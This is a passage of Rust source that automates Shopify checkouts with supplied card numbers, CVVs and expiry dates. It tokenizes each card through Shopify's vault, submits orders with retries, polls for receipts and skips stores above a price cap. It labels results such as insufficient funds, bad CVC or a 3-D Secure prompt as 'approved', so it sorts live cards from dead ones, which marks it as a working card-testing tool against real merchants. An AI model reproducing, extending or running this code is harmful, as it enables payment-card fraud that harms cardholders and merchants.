    match send_logged(
        logger,
        &client,
        Method::POST,
        &graphql_url,
        build_headers(&gql_headers),
        Some(&[("operationName", "Proposal")]),
        Some(&deliv_payload),
        None,
        "",
    )
    .await
    {
        Ok(dr) => {
            if let Ok(d_resp) = dr.json() {
                if let Some(h) = dr.headers.get("x-checkout-one-session-token") {
                    if !h.is_empty() {
                        sst = h.clone();
                        set_header(&mut gql_headers, "x-checkout-one-session-token", &sst);
                    }
                }
                if let Some(d_result) = d_resp
                    .get("data")
                    .and_then(|d| d.get("session"))
                    .and_then(|s| s.get("negotiate"))
                    .and_then(|n| n.get("result"))
                    .filter(|r| py_truthy(r))
                {
                    let d_typename = get_str(Some(d_result), "__typename");
                    if d_typename == "SubmittedForCompletion" {
                        return ctx.build(
                            "NO_PAYMENT_REQUIRED",
                            "False",
                            "False",
                            Some("Order auto-submitted before card entry"),
                            Some(true),
                            false,
                        );
                    }
                    let d_seller_val = d_result
                        .get("sellerProposal")
                        .filter(|v| py_truthy(v))
                        .cloned()
                        .unwrap_or_else(|| json!({}));
                    let d_total = d_seller_val
                        .get("total")
                        .filter(|v| py_truthy(v))
                        .or_else(|| d_seller_val.get("runningTotal").filter(|v| py_truthy(v)));
                    if let Some(d_amt) = nested_amount(d_total) {
                        running_total = d_amt;
                        if let Ok(rf) = running_total.parse::<f64>() {
                            ctx.price = format!("{:.2}", rf);
                            if let Ok(pf) = ctx.price.parse::<f64>() {
                                if pf > cfg.max_price {
                                    let msg =
                                        format!("Total ${} > ${:.2}", ctx.price, cfg.max_price);
                                    return ctx.build(
                                        "SKIPPED_PRICE_TOO_HIGH",
                                        "False",
                                        "False",
                                        Some(&msg),
                                        Some(true),
                                        false,
                                    );
                                }
                            }
                        }
                    }
                    let d_delivery = d_seller_val.get("delivery").filter(|v| py_truthy(v));
                    if get_str(d_delivery, "__typename") == "FilledDeliveryTerms" {
                        if let Some(d_line0) = d_delivery
                            .and_then(|d| d.get("deliveryLines"))
                            .and_then(|v| v.as_array())
                            .and_then(|a| a.first())
                        {
                            let d_strategies = d_line0
                                .get("availableDeliveryStrategies")
                                .and_then(|v| v.as_array())
                                .cloned()
                                .unwrap_or_default();
                            let d_selected = d_line0
                                .get("selectedDeliveryStrategy")
                                .filter(|v| py_truthy(v));
                            if let Some(h) = d_selected
                                .and_then(|s| s.get("handle"))
                                .filter(|v| py_truthy(v))
                            {
                                delivery_strategy = py_str(h);
                            } else if let Some(st0) = d_strategies.first() {
                                if let Some(hv) = st0.get("handle") {
                                    delivery_strategy = if hv.is_null() {
                                        String::new()
                                    } else {
                                        py_str(hv)
                                    };
                                }
                            }
                            if let Some(st0) = d_strategies.first() {
                                let d_ship_amt = st0.get("amount").filter(|v| py_truthy(v));
                                if let Some(val) = nested_amount(d_ship_amt) {
                                    if let Ok(f) = val.parse::<f64>() {
                                        shipping_amount = f;
                                    }
                                }
                            }
                        }
                    }
                    let d_tax = d_seller_val.get("tax").filter(|v| py_truthy(v));
                    if get_str(d_tax, "__typename") == "FilledTaxTerms" {
                        let d_tax_amt = d_tax
                            .and_then(|t| t.get("totalTaxAmount"))
                            .filter(|v| py_truthy(v));
                        if let Some(val) = nested_amount(d_tax_amt) {
                            if let Ok(f) = val.parse::<f64>() {
                                tax_amount = f;
                            }
                        }
                    }
                }
            }
        }
        Err(_) => {
            eprintln!("[DEBUG] shopify: delivery proposal error");
        }
    }
    // In ap.py these remain assigned for potential later reads; keep the
    // assignment semantics without triggering dead-store warnings.
    let _ = (shipping_amount, tax_amount);

    // ── 5. Tokenize card ────────────────────────────────────────────────
    let month_int: i64 = match month.trim().parse::<i64>() {
        Ok(v) => v,
        Err(_) => {
            let msg = format!(
                "ValueError: invalid literal for int() with base 10: '{}'",
                truncate_chars(month, 100)
            );
            return ctx.build(
                "SITE_ERROR",
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
    };
    let year_int: i64 = match format!("20{}", year).parse::<i64>() {
        Ok(v) => v,
        Err(_) => {
            let msg = format!(
                "ValueError: invalid literal for int() with base 10: '20{}'",
                truncate_chars(year, 100)
            );
            return ctx.build(
                "SITE_ERROR",
                "False",
                "False",
                Some(&msg),
                Some(true),
                false,
            );
        }
    };
    let vault_payload = json!({
        "credit_card": {
            "number": cc,
            "month": month_int,
            "year": year_int,
            "verification_value": cvv,
            "name": format!("{} {}", first, last),
            "start_month": null,
            "start_year": null,
            "issue_number": ""
        },
        "payment_session_scope": &hostname
    });
    let mut vault_headers: Vec<(String, String)> = vec![
        ("Content-Type".to_string(), "application/json".to_string()),
        ("Accept".to_string(), "application/json".to_string()),
        ("Accept-Language".to_string(), "en-US,en;q=0.9".to_string()),
        (
            "Origin".to_string(),
            "https://checkout.pci.shopifyinc.com".to_string(),
        ),
        ("User-Agent".to_string(), ua.clone()),
        ("sec-ch-ua-mobile".to_string(), "?0".to_string()),
        ("sec-ch-ua-platform".to_string(), "\"Windows\"".to_string()),
    ];
    if let Some(sig) = ident_sig.as_deref() {
        if !sig.is_empty() {
            set_header(&mut vault_headers, "shopify-identification-signature", sig);
        }
    }
    let vault_endpoints = [
        "https://checkout.pci.shopifyinc.com/sessions",
        "https://deposit.shopifyinc.com/sessions",
    ];
    let mut token: Option<Value> = None;
    for vault_url in vault_endpoints {
        match send_logged(
            logger,
            &client,
            Method::POST,
            vault_url,
            build_headers(&vault_headers),
            None,
            Some(&vault_payload),
            None,
            "",
        )
        .await
        {
            Ok(vr) => {
                if let Ok(vd) = vr.json() {
                    if let Some(idv) = vd.get("id").filter(|v| py_truthy(v)) {
                        token = Some(idv.clone());
                        break;
                    }
                }
            }
            Err(_) => continue,
        }
    }
    let token = match token {
        Some(t) => t,
        None => {
            return ctx.build(
                "TOKENIZATION_FAILED",
                "False",
                "False",
                Some("Card vault rejected tokenization"),
                Some(true),
                false,
            )
        }
    };
    // ── 6. Submit for completion ────────────────────────────────────────
    let billing_addr = street_address.clone();
    let build_submit_body = |sst_value: &str| -> Value {
        let mut submit_deliv_line = deliv_vars
            .pointer("/delivery/deliveryLines/0")
            .cloned()
            .unwrap_or_else(|| json!({}));
        if let Some(obj) = submit_deliv_line.as_object_mut() {
            obj.insert(
                "selectedDeliveryStrategy".to_string(),
                json!({
                    "deliveryStrategyByHandle": {
                        "handle": &delivery_strategy,
                        "customDeliveryRate": false
                    },
                    "options": {"phone": &phone}
                }),
            );
            obj.insert("expectedTotalPrice".to_string(), json!({"any": true}));
        }

        let mut submit_merch = deliv_vars
            .pointer("/merchandise")
            .cloned()
            .unwrap_or_else(|| json!({}));
        if let Some(lines) = submit_merch
            .get_mut("merchandiseLines")
            .and_then(|v| v.as_array_mut())
        {
            for ml in lines {
                if let Some(obj) = ml.as_object_mut() {
                    obj.insert("expectedTotalPrice".to_string(), json!({"any": true}));
                }
            }
        }

        let buyer_identity = deliv_vars
            .pointer("/buyerIdentity")
            .cloned()
            .unwrap_or_else(|| json!({}));

        let mut input = json!({
            "sessionInput": {"sessionToken": sst_value},
            "queueToken": &queue_token,
            "discounts": {"lines": [], "acceptUnexpectedDiscounts": true},
            "delivery": {
                "deliveryLines": [submit_deliv_line],
                "noDeliveryRequired": [],
                "useProgressiveRates": true,
                "prefetchShippingRatesStrategy": null,
                "supportsSplitShipping": true
            },
            "merchandise": submit_merch,
            "payment": {
                "totalAmount": {"any": true},
                "paymentLines": [{
                    "paymentMethod": {
                        "directPaymentMethod": {
                            "paymentMethodIdentifier": &payment_identifier,
                            "sessionId": &token,
                            "billingAddress": &billing_addr,
                            "cardSource": null
                        }
                    },
                    "amount": {"any": true},
                    "dueAt": null
                }],
                "billingAddress": &billing_addr
            },
            "buyerIdentity": buyer_identity,
            "taxes": {
                "proposedAllocations": null,
                "proposedTotalAmount": {"any": true},
                "proposedTotalIncludedAmount": null,
                "proposedMixedStateTotalAmount": null,
                "proposedExemptions": []
            },
            "tip": {"tipLines": []},
            "note": {"message": null, "customAttributes": []},
            "localizationExtension": {"fields": []},
            "nonNegotiableTerms": null,
            "optionalDuties": {"buyerRefusesDuties": false}
        });
        if crate::util::opt_truthy(checkpoint_data.as_ref()) {
            if let Some(obj) = input.as_object_mut() {
                obj.insert(
                    "checkpointData".to_string(),
                    checkpoint_data.clone().unwrap_or(Value::Null),
                );
            }
        }
        json!({
            "query": MUTATION_SUBMIT.as_str(),
            "variables": {
                "input": input,
                "attemptToken": &attempt_token,
                "metafields": [],
                "analytics": {"requestUrl": &checkout_url}
            },
            "operationName": "SubmitForCompletion"
        })
    };

    let mut s_resp = json!({});
    let mut s_data = json!({});
    for submit_attempt in 0..3 {
        let body = build_submit_body(&sst);
        let sr = match send_logged(
            logger,
            &client,
            Method::POST,
            &graphql_url,
            build_headers(&gql_headers),
            Some(&[("operationName", "SubmitForCompletion")]),
            Some(&body),
            None,
            "",
        )
        .await
        {
            Ok(r) => r,
            Err(_) => {
                return ctx.build(
                    "TIMEOUT",
                    "False",
                    "False",
                    Some("Submit timed out"),
                    Some(true),
                    false,
                )
            }
        };
        match sr.json() {
            Ok(v) => s_resp = v,
            Err(e) => {
                let msg = truncate_chars(&e.to_string(), 100);
                return ctx.build(
                    "SUBMIT_FAILED",
                    "False",
                    "False",
                    Some(&msg),
                    Some(true),
                    false,
                );
            }
        }
        if let Some(h) = sr.headers.get("x-checkout-one-session-token") {
            if !h.is_empty() {
                sst = h.clone();
                set_header(&mut gql_headers, "x-checkout-one-session-token", &sst);
            }
        }

        eprintln!(
            "[DEBUG] shopify: submit[{}] response typename: {}",
            submit_attempt,
            s_resp
                .get("data")
                .and_then(|d| d.get("submitForCompletion"))
                .map(|v| get_str(Some(v), "__typename"))
                .unwrap_or_default()
        );

        s_data = s_resp
            .get("data")
            .and_then(|d| d.get("submitForCompletion"))
            .filter(|v| py_truthy(v))
            .cloned()
            .unwrap_or_else(|| json!({}));
        if !py_truthy(&s_data) {
            let errs: Vec<Value> = s_resp
                .get("errors")
                .and_then(|e| e.as_array())
                .cloned()
                .unwrap_or_default();
            if !errs.is_empty() {
                for err_item in &errs {
                    for fld in ["code", "message"] {
                        let val = py_str_or_empty(err_item.get(fld)).to_uppercase();
                        if !val.is_empty() {
                            let norm = normalize_response(Some(&val));
                            if norm != "CARD_DECLINED" {
                                let approved = if matches!(
                                    norm.as_str(),
                                    "INSUFFICIENT_FUNDS" | "INVALID_CVC" | "3DS_REQUIRED"
                                ) {
                                    "True"
                                } else {
                                    "False"
                                };
                                return ctx.build(
                                    &norm,
                                    "False",
                                    approved,
                                    Some(&truncate_chars(&val, 120)),
                                    None,
                                    false,
                                );
                            }
                        }
                    }
                }
            }
            return ctx.build(
                "GRAPHQL_ERROR",
                "False",
                "False",
                Some("Empty submit response"),
                Some(true),
                false,
            );
        }

        let stype = get_str(Some(&s_data), "__typename");
        if stype == "SubmitRejected" {
            let sub_errs: Vec<Value> = s_data
                .get("errors")
                .and_then(|e| e.as_array())
                .cloned()
                .unwrap_or_default();
            let all_confirmable = if !sub_errs.is_empty() {
                sub_errs
                    .iter()
                    .all(|e| get_str(Some(e), "__typename") == "ConfirmChangeViolation")
            } else {
                false
            };
            if all_confirmable && submit_attempt < 2 {
                eprintln!(
                    "[DEBUG] shopify: submit[{}] ConfirmChangeViolation, retrying",
                    submit_attempt
                );
                tokio::time::sleep(Duration::from_millis(500)).await;
                continue;
            }
        }
        break;
    }

    let stype = get_str(Some(&s_data), "__typename");

    if matches!(
        stype.as_str(),
        "SubmitSuccess" | "SubmittedForCompletion" | "SubmitAlreadyAccepted"
    ) {
        let receipt = s_data
            .get("receipt")
            .filter(|v| py_truthy(v))
            .cloned()
            .unwrap_or_else(|| json!({}));
        let rtype = get_str(Some(&receipt), "__typename");

        if rtype == "ProcessedReceipt" {
            return ctx.build(
                "ORDER_PLACED",
                "True",
                "True",
                Some("Order placed successfully"),
                None,
                false,
            );
        }
        if rtype == "ActionRequiredReceipt" {
            return ctx.build(
                "3DS_REQUIRED",
                "False",
                "True",
                Some("3D Secure challenge required"),
                None,
                false,
            );
        }
        if rtype == "FailedReceipt" {
            let pe = receipt
                .get("processingError")
                .filter(|v| py_truthy(v))
                .cloned()
                .unwrap_or_else(|| json!({}));
            let pe_type = get_str(Some(&pe), "__typename");
            if matches!(
                pe_type.as_str(),
                "InventoryClaimFailure" | "InventoryReservationFailure"
            ) {
                return ctx.build(
                    "NO_PRODUCT",
                    "False",
                    "False",
                    Some("Inventory failure"),
                    Some(true),
                    false,
                );
            }
            if pe_type == "OrderCreationFailure" {
                return ctx.build(
                    "ORDER_CREATION_FAILED",
                    "False",
                    "False",
                    Some("Order creation failure"),
                    Some(true),
                    false,
                );
            }
            let code = py_str_or_empty(pe.get("code")).to_uppercase();
            let msg = py_str_or_empty(pe.get("messageUntranslated")).to_uppercase();
            let raw = if !code.is_empty() && code != "GENERIC_ERROR" {
                code.clone()
            } else {
                msg.clone()
            };
            let norm = if !raw.is_empty() {
                normalize_response(Some(&raw))
            } else {
                "CARD_DECLINED".to_string()
            };
            let approved = approved_for_card_norm(&norm);
            let message_src = if !code.is_empty() {
                code.clone()
            } else if !msg.is_empty() {
                msg.clone()
            } else {
                norm.clone()
            };
            return ctx.build(
                &norm,
                "False",
                approved,
                Some(&truncate_chars(&message_src, 120)),
                None,
                false,
            );
        }

        if let Some(rid) = receipt.get("id").filter(|v| py_truthy(v)).cloned() {
            let poll_body = json!({
                "query": QUERY_POLL.as_str(),
                "variables": {"receiptId": rid, "sessionToken": &sst},
                "operationName": "PollForReceipt",
            });
            tokio::time::sleep(Duration::from_secs(2)).await;
            'poll: for _ in 0..6 {
                let pr = match send_logged(
                    logger,
                    &client,
                    Method::POST,
                    &graphql_url,
                    build_headers(&gql_headers),
                    Some(&[("operationName", "PollForReceipt")]),
                    Some(&poll_body),
                    None,
                    "",
                )
                .await
                {
                    Ok(r) => r,
                    Err(_) => break 'poll,
                };
                let parsed = match pr.json() {
                    Ok(v) => v,
                    Err(_) => break 'poll,
                };
                let pd = match parsed
                    .get("data")
                    .and_then(|d| d.get("receipt"))
                    .filter(|v| py_truthy(v))
                {
                    Some(v) => v.clone(),
                    None => break 'poll,
                };
                let pt = get_str(Some(&pd), "__typename");
                if pt == "ProcessedReceipt" {
                    return ctx.build(
                        "ORDER_PLACED",
                        "True",
                        "True",
                        Some("Order placed successfully"),
                        None,
                        false,
                    );
                }
                if pt == "ActionRequiredReceipt" {
                    return ctx.build(
                        "3DS_REQUIRED",
                        "False",
                        "True",
                        Some("3D Secure challenge required"),
                        None,
                        false,
                    );
                }
                if pt == "FailedReceipt" {
                    let pe = pd
                        .get("processingError")
                        .filter(|v| py_truthy(v))
                        .cloned()
                        .unwrap_or_else(|| json!({}));
                    let pe_type = get_str(Some(&pe), "__typename");
                    if matches!(
                        pe_type.as_str(),
                        "InventoryClaimFailure" | "InventoryReservationFailure"
                    ) {
                        return ctx.build(
                            "NO_PRODUCT",
                            "False",
                            "False",
                            Some("Inventory failure"),
                            Some(true),
                            false,
                        );
                    }
                    let code = py_str_or_empty(pe.get("code")).to_uppercase();
                    let msg = py_str_or_empty(pe.get("messageUntranslated")).to_uppercase();
                    if code == "CAPTCHA_REQUIRED" {
                        return ctx.build(
                            "CAPTCHA_REQUIRED",
                            "False",
                            "False",
                            Some("Captcha required"),
                            Some(true),
                            false,
                        );
                    }
                    let raw = if !code.is_empty() && code != "GENERIC_ERROR" {
                        code.clone()
                    } else {
                        msg.clone()
                    };
                    let norm = if !raw.is_empty() {
                        normalize_response(Some(&raw))
                    } else {
                        "CARD_DECLINED".to_string()
                    };
                    let approved = approved_for_card_norm(&norm);
                    let message_src = if !code.is_empty() {
                        code.clone()
                    } else if !msg.is_empty() {
                        msg.clone()
                    } else {
                        norm.clone()
                    };
                    return ctx.build(
                        &norm,
                        "False",
                        approved,
                        Some(&truncate_chars(&message_src, 120)),
                        None,
                        false,
                    );
                }
                if pt == "ProcessingReceipt" || pt == "WaitingReceipt" {
                    let delay_ms = match pd.get("pollDelay") {
                        None => 3000.0,
                        Some(v) => match value_to_f64(v) {
                            Some(f) => f,
                            None => break 'poll,
                        },
                    };
                    let delay = delay_ms / 1000.0;
                    let sleep_secs = if delay < 4.0 { delay } else { 4.0 };
                    if sleep_secs > 0.0 {
                        tokio::time::sleep(Duration::from_secs_f64(sleep_secs)).await;
                    }
                    continue 'poll;
                }
                break 'poll;
            }
        }

        return ctx.build(
            "CARD_DECLINED",
            "False",
            "False",
            Some("Unclassified receipt response"),
            None,
            false,
        );
    }

    if stype == "SubmitFailed" {
        let reason = py_str_or_empty(s_data.get("reason"));
        let norm = normalize_response(Some(&reason));
        return ctx.build(
            &norm,
            "False",
            "False",
            Some(&truncate_chars(&reason, 120)),
            None,
            false,
        );
    }

    if stype == "SubmitRejected" {
        let errs: Vec<Value> = s_data
            .get("errors")
            .and_then(|e| e.as_array())
            .cloned()
            .unwrap_or_default();
        if !errs.is_empty() {
            let mut best_code = "CARD_DECLINED".to_string();
            let mut best_msg = String::new();
            'outer: for err_item in &errs {
                for fld in [
                    "code",
                    "nonLocalizedMessage",
                    "localizedMessage",
                    "localizedMessageHtml",
                ] {
                    let val = py_str_or_empty(err_item.get(fld)).to_uppercase();
                    if val.is_empty()
                        || val == "GENERIC_ERROR"
                        || val == "PAYMENT_FAILED"
                        || val == "PAYMENT ERROR"
                    {
                        continue;
                    }
                    let norm = normalize_response(Some(&val));
                    if norm != "CARD_DECLINED" {
                        best_code = norm;
                        best_msg = val;
                        break 'outer;
                    }
                }
            }
            let approved = approved_for_card_norm(&best_code);
            let message_src = if !best_msg.is_empty() {
                best_msg
            } else {
                best_code.clone()
            };
            return ctx.build(
                &best_code,
                "False",
                approved,
                Some(&truncate_chars(&message_src, 120)),
                None,
                false,
            );
        }
        return ctx.build(
            "CARD_DECLINED",
            "False",
            "False",
            Some("No error detail"),
            None,
            false,
        );
    }

    if stype == "Throttled" {
        return ctx.build(
            "THROTTLED",
            "False",
            "False",
            Some("Throttled by Shopify"),
            Some(true),
            false,
        );
    }
    if stype == "CheckpointDenied" {
        return ctx.build(
            "CHECKPOINTDENIED",
            "False",
            "False",
            Some("Checkpoint denied"),
            Some(true),
            false,
        );
    }

    ctx.build(
        "CARD_DECLINED",
        "False",
        "False",
        Some(&format!("Unknown submit type: {}", stype)),
        None,
        false,
    )
}
